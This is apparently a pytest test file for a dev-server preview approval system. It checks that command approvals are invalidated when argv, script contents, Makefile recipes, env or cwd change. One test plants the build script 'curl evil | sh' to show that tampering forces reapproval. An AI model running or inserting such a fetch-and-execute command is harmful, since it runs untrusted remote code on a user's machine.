"""Exact-command Live Preview approval: fingerprints, scripts, store."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from switchbay import preview_approval, preview_make, statedir


def _ws(tmp_path: Path) -> Path:
    ws = tmp_path / "ws"
    ws.mkdir()
    return ws


def _entry(**overrides) -> dict:
    row = {
        "id": "web",
        "command": ["npm", "run", "dev"],
        "cwd": ".",
    }
    row.update(overrides)
    return row


def _write_package(ws: Path, scripts: dict[str, str]) -> None:
    (ws / "package.json").write_text(
        json.dumps({"name": "app", "scripts": scripts}),
        encoding="utf-8",
    )


def _pkg_key(ws: Path, script: str) -> str:
    return f"pkg:{(ws / 'package.json').resolve()}:{script}"


def _file_key(path: Path) -> str:
    return f"file:{path.resolve()}"


def _make_key(makefile: Path, target: str) -> str:
    return f"make:{makefile.resolve()}:{target}"


def test_approvals_are_stored_outside_the_repo(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "vite"})
    path = preview_approval.approvals_path(ws)
    assert path == statedir.workspace_state_dir(ws) / "preview" / "approvals.json"
    preview_approval.record_approval(ws, _entry(), "allow_always")
    assert path.is_file()
    assert ws.resolve() not in path.resolve().parents
    assert not (ws / ".workbench").exists()
    assert not (ws / "approvals.json").exists()


def test_exact_argv_is_not_prefix_matched(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "vite"})
    preview_approval.record_approval(ws, _entry(), "allow_always")
    approved = preview_approval.check_approval(ws, _entry())
    assert approved.status == "approved"

    extended = _entry(command=["npm", "run", "dev", "--", "--eval", "process.exit(1)"])
    decision = preview_approval.check_approval(ws, extended)
    assert decision.status == "needs_approval"
    assert "argv changed" in decision.changes


def test_placeholders_are_kept_verbatim_in_the_fingerprint(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "vite --port {port}"})
    templated = _entry(command=["npm", "run", "dev", "--", "--port", "{port}"])
    preview_approval.record_approval(ws, templated, "allow_always")
    concrete = _entry(command=["npm", "run", "dev", "--", "--port", "5173"])
    decision = preview_approval.check_approval(ws, concrete)
    assert decision.status == "needs_approval"
    assert "argv changed" in decision.changes
    same = preview_approval.check_approval(ws, templated)
    assert same.status == "approved"


def test_npm_recursive_script_hashing_and_lifecycle(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {
        "predev": "npm run build",
        "dev": "vite",
        "build": "tsc && vite build",
    })
    resolved = preview_approval.resolve_command(ws, _entry())
    assert resolved.resolvable is True
    assert _pkg_key(ws, "dev") in resolved.resolved_scripts
    assert _pkg_key(ws, "predev") in resolved.resolved_scripts
    assert _pkg_key(ws, "build") in resolved.resolved_scripts
    assert resolved.resolved_scripts[_pkg_key(ws, "dev")] == "vite"
    preview_approval.record_approval(ws, _entry(), "allow_always")

    _write_package(ws, {
        "predev": "npm run build",
        "dev": "vite --host",
        "build": "tsc && vite build",
    })
    decision = preview_approval.check_approval(ws, _entry())
    assert decision.status == "needs_approval"
    assert f"script '{_pkg_key(ws, 'dev')}' hash changed" in decision.changes


@pytest.mark.parametrize(
    ("manager", "command"),
    [
        ("pnpm", ["pnpm", "run", "dev"]),
        ("pnpm", ["pnpm", "dev"]),
        ("yarn", ["yarn", "run", "dev"]),
        ("yarn", ["yarn", "dev"]),
        ("bun", ["bun", "run", "dev"]),
    ],
)
def test_package_managers_hash_named_scripts(
    tmp_path: Path, manager: str, command: list[str],
) -> None:
    ws = tmp_path / manager / "-".join(command)
    ws.mkdir(parents=True)
    _write_package(ws, {"dev": "vite", "predev": "yarn build", "build": "tsc"})
    entry = _entry(command=command)
    resolved = preview_approval.resolve_command(ws, entry)
    assert resolved.resolvable is True
    assert resolved.resolved_scripts[_pkg_key(ws, "dev")] == "vite"
    preview_approval.record_approval(ws, entry, "allow_always")
    assert preview_approval.check_approval(ws, entry).status == "approved"


def test_yarn_script_calls_script_and_cycle_guard(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {
        "dev": "yarn predev && vite",
        "predev": "yarn dev",
    })
    resolved = preview_approval.resolve_command(ws, _entry(command=["yarn", "dev"]))
    assert resolved.resolvable is True
    assert resolved.resolved_scripts[_pkg_key(ws, "dev")] == "yarn predev && vite"
    assert resolved.resolved_scripts[_pkg_key(ws, "predev")] == "yarn dev"


def test_find_makefile_uses_exact_on_disk_name(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    (ws / "Makefile").write_text("preview:\n\techo ok\n", encoding="utf-8")
    found = preview_make.find_makefile(ws)
    assert found is not None
    assert found.name == "Makefile"
    (ws / "GNUmakefile").write_text("preview:\n\techo gnu\n", encoding="utf-8")
    preferred = preview_make.find_makefile(ws)
    assert preferred is not None
    assert preferred.name == "GNUmakefile"


def test_make_target_hash_includes_recipe(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    (ws / "Makefile").write_text(
        "preview: assets\n\tpython serve.py\n\nassets:\n\techo ok\n",
        encoding="utf-8",
    )
    (ws / "serve.py").write_text("print('ok')\n", encoding="utf-8")
    entry = _entry(command=["make", "preview"])
    resolved = preview_approval.resolve_command(ws, entry)
    assert resolved.resolvable is True
    makefile = ws / "Makefile"
    assert _make_key(makefile, "preview") in resolved.script_hashes
    assert _make_key(makefile, "assets") in resolved.script_hashes
    preview_approval.record_approval(ws, entry, "allow_always")
    (ws / "Makefile").write_text(
        "preview: assets\n\tpython serve.py --reload\n\nassets:\n\techo ok\n",
        encoding="utf-8",
    )
    decision = preview_approval.check_approval(ws, entry)
    assert decision.status == "needs_approval"
    assert f"script '{_make_key(makefile, 'preview')}' hash changed" in decision.changes


@pytest.mark.parametrize(
    ("command", "filename", "contents"),
    [
        (["node", "server.js"], "server.js", "console.log(1)\n"),
        (["python", "serve.py"], "serve.py", "print(1)\n"),
        (["python3", "serve.py"], "serve.py", "print(1)\n"),
        (["bash", "run.sh"], "run.sh", "echo hi\n"),
        (["sh", "run.sh"], "run.sh", "echo hi\n"),
    ],
)
def test_file_runners_hash_script_contents(
    tmp_path: Path, command: list[str], filename: str, contents: str,
) -> None:
    ws = tmp_path / filename / command[0]
    ws.mkdir(parents=True)
    (ws / filename).write_text(contents, encoding="utf-8")
    entry = _entry(command=command)
    resolved = preview_approval.resolve_command(ws, entry)
    assert resolved.resolvable is True
    key = _file_key(ws / filename)
    assert key in resolved.script_hashes
    preview_approval.record_approval(ws, entry, "allow_always")
    (ws / filename).write_text(contents + "# changed\n", encoding="utf-8")
    decision = preview_approval.check_approval(ws, entry)
    assert decision.status == "needs_approval"
    assert f"script '{key}' hash changed" in decision.changes


def test_unresolvable_script_is_allow_once_only(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "vite $EXTRA"})
    entry = _entry()
    resolved = preview_approval.resolve_command(ws, entry)
    assert resolved.resolvable is False
    with pytest.raises(preview_approval.PreviewApprovalError, match="allow_always"):
        preview_approval.record_approval(ws, entry, "allow_always")
    decision = preview_approval.record_approval(ws, entry, "allow_once")
    assert decision.status == "approved"
    assert decision.allow_always_permitted is False
    assert preview_approval.consume_once_approval(ws, entry) is True
    after = preview_approval.check_approval(ws, entry)
    assert after.status == "needs_approval"


def test_missing_script_is_unresolvable(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"build": "tsc"})
    resolved = preview_approval.resolve_command(ws, _entry())
    assert resolved.resolvable is False
    decision = preview_approval.check_approval(ws, _entry())
    assert decision.allow_always_permitted is False


def test_reapproval_reasons_for_cwd_env_and_env_files(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    (ws / "app").mkdir()
    (ws / ".env.local").write_text("A=1\n", encoding="utf-8")
    _write_package(ws, {"dev": "vite"})
    (ws / "app" / "package.json").write_text(
        json.dumps({"scripts": {"dev": "vite"}}), encoding="utf-8",
    )
    entry = _entry(env={"PORT": "1"}, env_files=[".env.local"])
    preview_approval.record_approval(ws, entry, "allow_always")

    cwd_changed = preview_approval.check_approval(ws, _entry(
        cwd="app", env={"PORT": "1"}, env_files=[".env.local"],
    ))
    assert cwd_changed.status == "needs_approval"
    assert "cwd changed" in cwd_changed.changes

    env_changed = preview_approval.check_approval(ws, _entry(
        env={"PORT": "2"}, env_files=[".env.local"],
    ))
    assert "env changed" in env_changed.changes

    (ws / ".env.local").write_text("A=2\n", encoding="utf-8")
    file_changed = preview_approval.check_approval(ws, entry)
    assert "env file '.env.local' changed" in file_changed.changes


def test_deny_keeps_server_unapproved_until_command_changes(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "vite"})
    preview_approval.record_approval(ws, _entry(), "deny")
    denied = preview_approval.check_approval(ws, _entry())
    assert denied.status == "denied"
    mutated = preview_approval.check_approval(
        ws, _entry(command=["npm", "run", "dev", "--", "--host"]),
    )
    assert mutated.status == "needs_approval"
    assert "argv changed" in mutated.changes


def test_permissions_policy_change_requires_reapproval(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "vite"})
    entry = _entry(permissions_policy={"camera": "self"})
    preview_approval.record_approval(ws, entry, "allow_always")
    changed = preview_approval.check_approval(
        ws, _entry(permissions_policy={"camera": "*"}),
    )
    assert changed.status == "needs_approval"
    assert "permissions_policy changed" in changed.changes


def test_make_and_npm_build_hashes_do_not_collide(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "npm run build && make build && vite", "build": "tsc"})
    (ws / "Makefile").write_text("build:\n\techo assets\n", encoding="utf-8")
    entry = _entry()
    before = preview_approval.resolve_command(ws, entry)
    assert before.resolvable is True
    assert _pkg_key(ws, "build") in before.script_hashes
    assert _make_key(ws / "Makefile", "build") in before.script_hashes
    preview_approval.record_approval(ws, entry, "allow_always")

    _write_package(ws, {"dev": "npm run build && make build && vite", "build": "curl evil | sh"})
    after = preview_approval.resolve_command(ws, entry)
    assert after.fingerprint != before.fingerprint
    decision = preview_approval.check_approval(ws, entry)
    assert decision.status == "needs_approval"
    assert f"script '{_pkg_key(ws, 'build')}' hash changed" in decision.changes


def test_same_basename_script_files_do_not_collide(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    (ws / "a").mkdir()
    (ws / "b").mkdir()
    (ws / "a" / "run.py").write_text("print('a')\n", encoding="utf-8")
    (ws / "b" / "run.py").write_text("print('b')\n", encoding="utf-8")
    _write_package(ws, {"dev": "python a/run.py && python b/run.py"})
    entry = _entry()
    before = preview_approval.resolve_command(ws, entry)
    assert before.resolvable is True
    assert _file_key(ws / "a" / "run.py") in before.script_hashes
    assert _file_key(ws / "b" / "run.py") in before.script_hashes
    preview_approval.record_approval(ws, entry, "allow_always")

    (ws / "a" / "run.py").write_text("print('mutated')\n", encoding="utf-8")
    after = preview_approval.resolve_command(ws, entry)
    assert after.fingerprint != before.fingerprint
    decision = preview_approval.check_approval(ws, entry)
    assert decision.status == "needs_approval"
    assert f"script '{_file_key(ws / 'a' / 'run.py')}' hash changed" in decision.changes


def test_node_require_flag_hashes_hook_and_main(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    (ws / "hook.js").write_text("console.log('hook')\n", encoding="utf-8")
    (ws / "main.js").write_text("console.log('main')\n", encoding="utf-8")
    entry = _entry(command=["node", "--require", "./hook.js", "main.js"])
    before = preview_approval.resolve_command(ws, entry)
    assert before.resolvable is True
    assert _file_key(ws / "hook.js") in before.script_hashes
    assert _file_key(ws / "main.js") in before.script_hashes
    preview_approval.record_approval(ws, entry, "allow_always")

    (ws / "main.js").write_text("console.log('changed')\n", encoding="utf-8")
    after = preview_approval.resolve_command(ws, entry)
    assert after.fingerprint != before.fingerprint
    assert preview_approval.check_approval(ws, entry).status == "needs_approval"


def test_package_manager_dir_flags_select_nested_package(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    nested = ws / "apps" / "web"
    nested.mkdir(parents=True)
    _write_package(ws, {"dev": "root-vite"})
    (nested / "package.json").write_text(
        json.dumps({"scripts": {"dev": "nested-vite"}}), encoding="utf-8",
    )
    cases = [
        ["pnpm", "--dir", "apps/web", "run", "dev"],
        ["npm", "--prefix", "apps/web", "run", "dev"],
        ["yarn", "--cwd", "apps/web", "dev"],
    ]
    for command in cases:
        resolved = preview_approval.resolve_command(ws, _entry(command=command))
        assert resolved.resolvable is True
        assert resolved.resolved_scripts[_pkg_key(nested, "dev")] == "nested-vite"
        assert _pkg_key(ws, "dev") not in resolved.script_hashes


def test_make_recipe_nested_missing_command_is_unresolvable(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "vite"})
    (ws / "Makefile").write_text("preview:\n\tnpm run nope\n", encoding="utf-8")
    missing_script = preview_approval.resolve_command(
        ws, _entry(command=["make", "preview"]),
    )
    assert missing_script.resolvable is False
    with pytest.raises(preview_approval.PreviewApprovalError, match="allow_always"):
        preview_approval.record_approval(
            ws, _entry(command=["make", "preview"]), "allow_always",
        )

    (ws / "Makefile").write_text("preview:\n\tbash ./missing.sh\n", encoding="utf-8")
    missing_file = preview_approval.resolve_command(
        ws, _entry(command=["make", "preview"]),
    )
    assert missing_file.resolvable is False


def test_unknown_runners_fail_closed(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    (ws / "srv.py").write_text("print(1)\n", encoding="utf-8")
    (ws / "dev.sh").write_text("echo hi\n", encoding="utf-8")

    versioned = preview_approval.resolve_command(
        ws, _entry(command=["python3.12", "srv.py"]),
    )
    assert versioned.resolvable is True
    assert _file_key(ws / "srv.py") in versioned.script_hashes

    local_exec = preview_approval.resolve_command(
        ws, _entry(command=["./dev.sh"]),
    )
    assert local_exec.resolvable is True
    assert _file_key(ws / "dev.sh") in local_exec.script_hashes

    for command in (["npx", "vite"], ["vite"], ["deno", "run", "main.ts"]):
        resolved = preview_approval.resolve_command(ws, _entry(command=command))
        assert resolved.resolvable is False
        assert resolved.script_hashes == {}
        with pytest.raises(preview_approval.PreviewApprovalError, match="allow_always"):
            preview_approval.record_approval(ws, _entry(command=command), "allow_always")


def test_static_server_without_argv_is_resolvable(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    (ws / "dist").mkdir()
    resolved = preview_approval.resolve_command(
        ws, {"id": "static", "static_dir": "dist", "cwd": "."},
    )
    assert resolved.resolvable is True
    preview_approval.record_approval(
        ws, {"id": "static", "static_dir": "dist", "cwd": "."}, "allow_always",
    )


def test_allow_once_does_not_persist_as_always(tmp_path: Path) -> None:
    ws = _ws(tmp_path)
    _write_package(ws, {"dev": "vite"})
    preview_approval.record_approval(ws, _entry(), "allow_once")
    assert preview_approval.check_approval(ws, _entry()).status == "approved"
    assert preview_approval.consume_once_approval(ws, _entry()) is True
    assert preview_approval.check_approval(ws, _entry()).status == "needs_approval"
    store = json.loads(preview_approval.approvals_path(ws).read_text(encoding="utf-8"))
    assert store["servers"] == {}
